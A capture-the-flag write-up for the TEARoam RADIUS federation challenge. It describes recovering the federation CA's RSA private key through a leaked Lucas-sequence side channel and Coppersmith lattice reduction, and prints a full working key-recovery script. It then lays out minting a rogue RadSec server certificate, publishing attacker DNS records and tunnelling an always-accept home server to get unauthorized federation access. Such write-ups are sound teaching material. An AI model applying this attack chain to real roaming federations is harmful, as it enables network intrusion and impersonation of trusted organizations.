<!-- Archive Writeup — TEARoam (NHNC 2026, whale120, 500 pts). -->

# TEARoam — whale120 (500 pts)

**Flag:** `NHNC{Cant_afford_2_buy_OpenRo..nAh_TEAR0am_c3rt_so_I_se1f-signed_0ne}`

## Challenge

> TeaGod Technology has recently launched a brand-new enterprise wireless roaming service: TEARoam.
>
> By joining the TEARoam federation, users can log in to the network at different locations using
> their original organization accounts, without needing to apply for new accounts or remember the
> password for each venue. For enterprises, schools, and large-scale events, this is a highly
> convenient solution.
>
> However, convenience usually comes at a cost. TEARoam's official plan is extremely expensive, and
> only authorized organizations are allowed to formally join the federation.
>
> Can you bypass their authorization mechanism and join the system without paying?
>
> `udp://tearoam.teagod.tech:1812`
>
> Flag format: `NHNC{...}`
>
> Chal by whale120 & chilin.h

Handout: `tearoam.tar.gz`.

## Recon

The handout is a two-container eduroam/OpenRoaming-style RADIUS federation edge, `compose.yaml` +
per-service config:

```
tearoam/
├── compose.yaml
├── freeradius/                       # public edge, udp/1812+1813, exposed to the internet
│   ├── Dockerfile
│   └── config/
│       ├── clients.conf              # client 0.0.0.0/0 secret "testing123"
│       ├── proxy.conf                # realm DEFAULT -> home_server 172.30.0.20 (radsecproxy), secret 7a12e64c09d83b5f90b76ab4ef311d9e
│       └── default                   # site logic incl. the flag-release rule
└── radsecproxy/                      # internal-only, TLS ("RadSec") outbound relay
    ├── Dockerfile
    ├── radsecproxy.conf              # realm * -> dynamic RadSec discovery (RFC 7585)
    └── certs/
        ├── ca.crt                    # the federation trust anchor (2048-bit RSA)
        ├── gen_ca.py                 # the script that GENERATED the CA keypair
        ├── gen_ca_log.txt            # its "log" — a partial leak of the CA private key
        ├── radsec-client.crt/.key    # radsecproxy's own OUTBOUND TLS client cert (a dead end — see below)
```

Reading the two config files that matter:

`freeradius/config/proxy.conf` — every non-NULL realm is proxied, `nostrip`:

```
home_server radsecproxy_auth { ipaddr = 172.30.0.20; port = 1812; proto = udp; secret = 7a12e64c09d83b5f90b76ab4ef311d9e; }
realm DEFAULT { auth_pool = radsecproxy_auth_pool; acct_pool = radsecproxy_acct_pool; nostrip }
```

`freeradius/config/default` — the flag-release policy, right after the proxy reply is folded back in:

```
#  CTF flag release policy.
#  Proxy-To-Realm is only set for requests routed to a home server.
if (&control:Proxy-To-Realm && (&request:Packet-Type == Access-Request) && (&reply:Packet-Type == Access-Accept)) {
    update reply { &Reply-Message := "$ENV{CTF_FLAG}" }
}
```

`radsecproxy/radsecproxy.conf` — internal radsecproxy has no static home-server list for arbitrary
realms; it does **RFC 7585 dynamic peer discovery** over TLS ("RadSec"):

```
tls outbound {
    CACertificateFile /etc/radsecproxy/pki/ca.crt
    CertificateFile /etc/radsecproxy/pki/radsec-client.crt
    CertificateKeyFile /etc/radsecproxy/pki/radsec-client.key
}
server dynamic-auth { type tls; secret radsec; tls outbound; DynamicLookupCommand naptr:aaa+auth:radius.tls.tcp; }
realm * { server dynamic-auth; accountingServer dynamic-accounting; }
```

Three facts fall out of this recon immediately:

1. The flag is gated on **any** proxied request coming back `Access-Accept` — it does not care which
   realm, only that `control:Proxy-To-Realm` was set (i.e. the request left the box and a *home
   server* answered it).
2. radsecproxy trusts a home server purely by **TLS certificate chaining to `ca.crt`** — there is no
   allowlist of home-server IPs/hostnames for realm `*`, only "discover it via DNS (NAPTR → SRV), then
   TLS-verify against our CA."
3. The leaked `radsec-client.crt/.key` is radsecproxy's own **outbound client** identity — trying to
   reuse it as a rogue *server* cert was a dead end (`solve/attempt-codex-07`): OpenSSL/radsecproxy
   reject it for `serverAuth` with `unsupported certificate purpose`. The only way to become a trusted
   *home server* is a fresh cert **signed by the CA itself**.

That reframes the whole challenge: this is not a RADIUS/EAP protocol bug. It is "steal the federation's
root CA key, then use RFC 7585 dynamic discovery exactly as designed" to become a trusted home
organization for a realm you invent, without ever being "authorized."

## Vulnerability / key insight

**1. Trust is rooted in "DNS says this realm's home server is X" + "X's TLS cert chains to our CA" —
nothing else.** This is exactly how real eduroam/OpenRoaming dynamic discovery works (RFC 7585): a
visited-network proxy has no idea in advance which organizations exist; it looks up
`NAPTR aaa+auth:radius.tls.tcp` for the realm in the request, follows it to a `_radsec._tcp` SRV
record, and TLS-connects to whatever host that names. The *entire* security model collapses to "who
holds a certificate the CA signed." Compromise the CA once, and you can mint an identity for **any**
realm you can put DNS records under — you don't need to compromise TeaGod's network at all.

**2. The CA's RSA key was generated with a fatal side channel.** `gen_ca.py` builds a normal
2048-bit RSA key (`p`, `q` each 1024-bit), but then "logs" more than it should. Instead of printing
`n`/`e` only, it also emits `w = [(r_i, a_i, f(a_i, s, r_i)) for i in 1..9]` where:

- `s = p // 2^508` — the **high ~516 bits of the secret prime `p`** (only the low 508 bits are
  actually unknown),
- `f(x, n, p)` is a Lucas-sequence-style exponentiation in the ring $\mathbb{Z}[\sqrt{D}]/(p)$ (the
  `mul`/`f` helpers implement $x \mapsto x^n$ inside a quadratic extension), evaluated at 9 small
  public primes $r_i$ (~62-bit) with public bases $a_i$.

Each triple `(r_i, a_i, f(a_i, s, r_i))` is a **discrete-log oracle for `s` modulo the order of the
subgroup generated by `a_i` in that Lucas construction** (order dividing $r_i \mp 1$, depending on the
Legendre symbol of the discriminant $D$ mod $r_i$). Solving 9 independent discrete logs (baby-step/
giant-step is trivial at ~62 bits each) and CRTing the results together recovers `s` **exactly** — the
product of the 9 group orders comfortably exceeds `s`'s ~516 bits, so the CRT pins a unique answer.
This decoding step was done directly against the published `gen_ca_log.txt`; the recovered value:

$$s = p \gg 508 = 177952335117050766702770246656441454225537853430470785425728983265259954662447302610987892392425324614524734211566013569344852309007183436461815221190819821$$

**3. Once `s` (the high bits of `p`) is known, this is a textbook Coppersmith known-high-bits RSA
factorization** — but at an unusually tight margin:

$$f(x) = x + s\cdot 2^{508} \pmod n, \qquad |x_0| < X = 2^{508}$$

Coppersmith's bound for a degree-1 (monic) polynomial with modulus factor $\beta = 0.5$ (an RSA prime)
is $X < n^{\beta^2/\delta} = n^{0.25}$. With $n$ 2048-bit, $n^{0.25} = 2^{512}$ — and $X = 2^{508}$ is
only **4 bits** under that bound. That razor-thin margin forces $\varepsilon \le 1/512$ in the
standard Coppersmith parameterization, which in turn forces a **large** Howgrave-Graham lattice
($m \approx 87$, $t \approx 88$, dimension $\approx 175$) to stay provably inside the bound. A quick
lattice (e.g. Sage's `f.small_roots(epsilon=1/100)`, or hand-rolled $m,t \sim 20$) is nowhere near
enough slack and simply returns no root — confirmed empirically (see Exploitation below); a
production run needs both the larger dimension *and* `flatter` (an LLL-family reduction algorithm
that is dramatically faster than classic LLL/BKZ at this size) to finish in practical time.

**4. The flag-release condition itself is intentionally loose.** It fires on *any* realm, so a rogue
realm you invent (`roam.jeromegroup.org`) that gets proxied and comes back `Access-Accept` satisfies it
just as well as a legitimate TeaGod member org would.

**General, reusable lessons:**
- **RFC 7585 dynamic RADIUS federations trust the CA, not the realm.** If you can get a CA-signed
  cert and control DNS for *some* realm, you're a full federation member — this is a real-world
  eduroam/OpenRoaming design property, not a bug in radsecproxy.
- **"Leaking a Lucas-sequence value at a public modulus" is a discrete-log oracle in disguise.** Any
  custom recurrence over $\mathbb{Z}[\sqrt{D}]/(p)$ evaluated at small public primes is solvable via
  BSGS + CRT — recognize the shape (`mul`/`f` implementing fast exponentiation via a 2×2-ish recurrence)
  rather than treating it as opaque.
- **Always compute the exact Coppersmith bound before giving up.** `X` vs $N^{\beta^2/\delta}$ with a
  few bits of slack is still solvable — it just needs a much bigger, `flatter`-reduced lattice instead
  of the "quick" small-`m` attempt everyone tries first.

## Exploitation

### Step 1 — recover the CA's RSA private key

Decode `s` from the 9 `(r, a, f(a,s,r))` triples in `gen_ca_log.txt` (BSGS discrete log per small prime
+ CRT — see the key insight above), then run known-high-bits Coppersmith on the CA modulus:

```python
# writeup/submission/solve/solve.py  — CA-key recovery (Coppersmith known-high-bits, m=87 t=88)
import sys
sys.set_int_max_str_digits(0)
import subprocess

n = 17253232154735261892658403389395078893161518805541813834092249590052814764601052732745091262786329705308654716421340923472232665348575603779198197469287328789986597194345464229476503342807872766948410659221714503669919008447321758407800152062765728586648362650719420941046111367052660626444102272783969124749869239284216871425041073004357538837966273538919123051507456195596948582910245580466287185080700444656388035359671007183912277267018278036806603476189993361284347316530989294319722251232852976848349500936280079462375960612303616628499575602168982082039272819191063173231197934966006052259797808107678363651707

# s = p >> 508, recovered by BSGS+CRT over the 9 (r_i, a_i, f_i) leaks in gen_ca_log.txt
s = 177952335117050766702770246656441454225537853430470785425728983265259954662447302610987892392425324614524734211566013569344852309007183436461815221190819821
B = 1 << 508
c = (s * B) % n

# --- Howgrave-Graham lattice for f(x) = x + c (monic, deg 1), root x0 = p - c, |x0| < X ---
def poly_mul(a, b):
    r = [0] * (len(a) + len(b) - 1)
    for i, ai in enumerate(a):
        if ai:
            for j, bj in enumerate(b):
                r[i + j] += ai * bj
    return r

def poly_pow(a, e):
    r = [1]
    for _ in range(e):
        r = poly_mul(r, a)
    return r

def build_lattice(n, c, X, m, t):
    f = [c, 1]
    rows = []
    for i in range(m):
        scaled = [coef * n ** (m - i) for coef in poly_pow(f, i)]
        rows.append(scaled)
    fm = poly_pow(f, m)
    for i in range(t):
        rows.append([0] * i + fm)
    ncols = max(len(r) for r in rows)
    return [[(r[k] if k < len(r) else 0) * (X ** k) for k in range(ncols)] for r in rows], ncols

def flatter_reduce(mat):
    text = "[" + " ".join("[" + " ".join(str(x) for x in row) + "]" for row in mat) + "]"
    out = subprocess.run(["flatter"], input=text, capture_output=True, text=True, timeout=1800).stdout
    rows, depth, cur = [], 0, ""
    for ch in out.strip()[1:-1]:
        if ch == "[":
            depth += 1; cur = "" if depth == 1 else cur
        elif ch == "]":
            depth -= 1
            if depth == 0:
                rows.append([int(x) for x in cur.split()])
        else:
            cur += ch
    return rows

def int_roots(coeffs_lh, X):
    while coeffs_lh and coeffs_lh[-1] == 0:
        coeffs_lh.pop()
    def ev(x):
        r = 0
        for co in reversed(coeffs_lh):
            r = r * x + co
        return r
    pts = sorted({0, X, -X} | {s * (1 << k) for k in range(X.bit_length() + 1) for s in (1, -1)})
    roots = set()
    for a, b in zip(pts, pts[1:]):
        fa, fb = ev(a), ev(b)
        if fa == 0: roots.add(a)
        if fb == 0: roots.add(b)
        if fa == 0 or fb == 0 or fa * fb > 0:
            continue
        lo, hi, flo = a, b, fa
        while hi - lo > 1:
            mid = (lo + hi) // 2
            fm = ev(mid)
            if fm == 0:
                roots.add(mid); break
            lo, flo = (lo, flo) if flo * fm > 0 else (mid, fm)
            hi = mid if flo * fm < 0 else hi
    return sorted(roots)

if __name__ == "__main__":
    m, t = 87, 88          # dimension 175 — required to stay within the ~4-bit-slack Coppersmith bound
    mat, ncols = build_lattice(n, c, B, m, t)
    for row in flatter_reduce(mat):
        g = [row[k] // (B ** k) for k in range(ncols)]
        for x0 in int_roots(g, B):
            p = c + x0
            if 1 < p < n and n % p == 0:
                q = n // p
                print("p =", p)
                print("q =", q)
                print("d =", pow(65537, -1, (p - 1) * (q - 1)))
                raise SystemExit(0)
    print("no root in this basis")
```

Result: this exact script (`writeup/submission/solve/solve.py`) was independently re-run end to end for this writeup — `flatter` reduces the 175x175 lattice in **~766s (~13 min)**, total wall clock **~785s**, and recovers

$$p = 149121920620887235489793066647598105864596535406270379307629830739565146637034818000934202925975833737008392366186022669982435326835723992694191115096064450666065585515012629286507096503187697142277071943624790504054697111677855238515065150910149248536819367112996193329721092408801533679739727939134900363137$$

which satisfies `n % p == 0` and matches `ca.crt`'s public modulus exactly (cross-checked against the CA private key recovered during the live solve). With `p, q = n // p` in hand, `d = e^-1 mod (p-1)(q-1)` completes the CA private key.

### Step 2 — mint a rogue RadSec home-server certificate

Sign a fresh server certificate with the recovered CA key. Give it every SAN that might get checked
(the tunnel host, the invented realm, the challenge's own domain) so SNI/hostname verification never
gets in the way:

```
subject = CN=radsec.jeromegroup.org
issuer  = O=TeaGod Technology, CN=TEARoam Wireless Roaming Alliance CA
X509v3 Subject Alternative Name:
    DNS:bore.pub, DNS:roam.jeromegroup.org, DNS:radsec.jeromegroup.org,
    DNS:jeromegroup.org, DNS:*.jeromegroup.org, DNS:tearoam.teagod.tech
```

### Step 3 — stand up the rogue "home server" and expose it publicly

`radsecproxy`'s `server dynamic-auth` block hardcodes `secret radsec` (RFC 6614's fixed default RadSec
shared secret) for every dynamically-discovered peer, so the rogue server just needs to speak
RADIUS-over-TLS on that secret and answer `Access-Accept` (wrapped in `EAP-Success` when the request
carried EAP) to anything:

```python
# writeup/submission/solve/radsec_accept.py
# Rogue RadSec home server: answers every Access-Request with Access-Accept.
# Cert is signed by the recovered CA so radsecproxy trusts it. Secret = "radsec" (RFC 6614 fixed).
```
(full script in `writeup/submission/solve/radsec_accept.py`)

No VPS was purchased or provisioned — the server runs on the solver's own laptop and is made publicly
reachable with a `bore` TCP tunnel (`bore.pub:<port>` → `localhost:2083`). This is the flag's own joke:
*"can't afford to buy an OpenRoaming cert... so I self-signed one"* — except it's not self-signed, it's
CA-signed with the CA's own stolen key.

### Step 4 — point attacker-controlled DNS at the tunnel

For the invented realm `roam.jeromegroup.org`, publish exactly the records `radsecproxy`'s
`DynamicLookupCommand naptr:aaa+auth:radius.tls.tcp` expects (NAPTR → SRV, RFC 7585):

```
NAPTR   roam.jeromegroup.org.            10 10 "S" "aaa+auth:radius.tls.tcp" "" _radsec._tcp.roam.jeromegroup.org.
SRV     _radsec._tcp.roam.jeromegroup.org. 0 0 <bore-port> bore.pub.
```

### Step 5 — trigger

Send a public EAP-Identity Access-Request for `user@roam.jeromegroup.org` to the challenge's own edge:

```python
# writeup/submission/solve/trigger.py
# Public trigger: EAP-Identity Access-Request to the challenge FreeRADIUS.
# realm roam.jeromegroup.org -> proxied -> radsecproxy -> (our rogue home server) -> Access-Accept -> flag.
```
(full script in `writeup/submission/solve/trigger.py`)

Chain, end to end:

```
trigger.py  --EAP-Identity user@roam.jeromegroup.org-->  tearoam.teagod.tech:1812  (secret testing123)
  realm DEFAULT (nostrip) --UDP proxy, secret 7a12e64c09d83b5f90b76ab4ef311d9e-->  radsecproxy:1812
  realm * --NAPTR/SRV dynamic discovery--> roam.jeromegroup.org --> bore.pub:<port>
  --TLS, verified against ca.crt (now signed by OUR recovered CA key)--> radsec_accept.py
  --Access-Accept + EAP-Success (secret "radsec")--> back through radsecproxy --> FreeRADIUS
  control:Proxy-To-Realm && reply==Access-Accept --> Reply-Message := $ENV{CTF_FLAG}
```

`radsec_accept.py`'s server log confirms three independent successful round-trips (`Access-Accept` x3),
i.e. the exploit reproduces reliably, not by a one-off race.

## Flag + lesson

`NHNC{Cant_afford_2_buy_OpenRo..nAh_TEAR0am_c3rt_so_I_se1f-signed_0ne}`

**Why it worked:** RADIUS federations built on RFC 7585 dynamic peer discovery authenticate home
servers *purely* by "does your TLS cert chain to our CA" plus "does DNS say you're the realm's home
server" — there is no per-organization allowlist to bypass. That makes the CA private key the *entire*
trust root for every member org simultaneously. The challenge authors deliberately broke that root: the
"CA generation log" leaked the high bits of one RSA prime through a Lucas-sequence discrete-log
side channel, and the remaining ~508 low bits fell to a large, `flatter`-reduced Coppersmith lattice
(only 4 bits of slack under the theoretical $n^{1/4}$ bound — small margins are still exploitable with
enough lattice dimension). Once the CA key is stolen, minting a trusted "home server" identity for a
realm you invent and pointing DNS at your own laptop (tunnelled out with `bore`, no VPS needed) is
enough to become an unauthorized-but-fully-trusted TEARoam federation member, satisfying the
FreeRADIUS flag-release condition (`Proxy-To-Realm && Access-Accept`) for a realm nobody ever paid for.

**Reusable lesson:** when a crypto challenge's "randomness" artifact looks like an innocuous log file,
check every value it prints, not just the public key — a recurrence relation evaluated at small public
primes is very often a disguised discrete-log oracle recoverable by BSGS + CRT. And never dismiss a
Coppersmith attack just because a naive `small_roots(epsilon=1/100)` call finds nothing — compute the
exact bound ($X$ vs $N^{\beta^2/\delta}$) first; a few bits of slack just means you need a much bigger
lattice and a fast reduction algorithm (`flatter`) instead of plain LLL/BKZ.
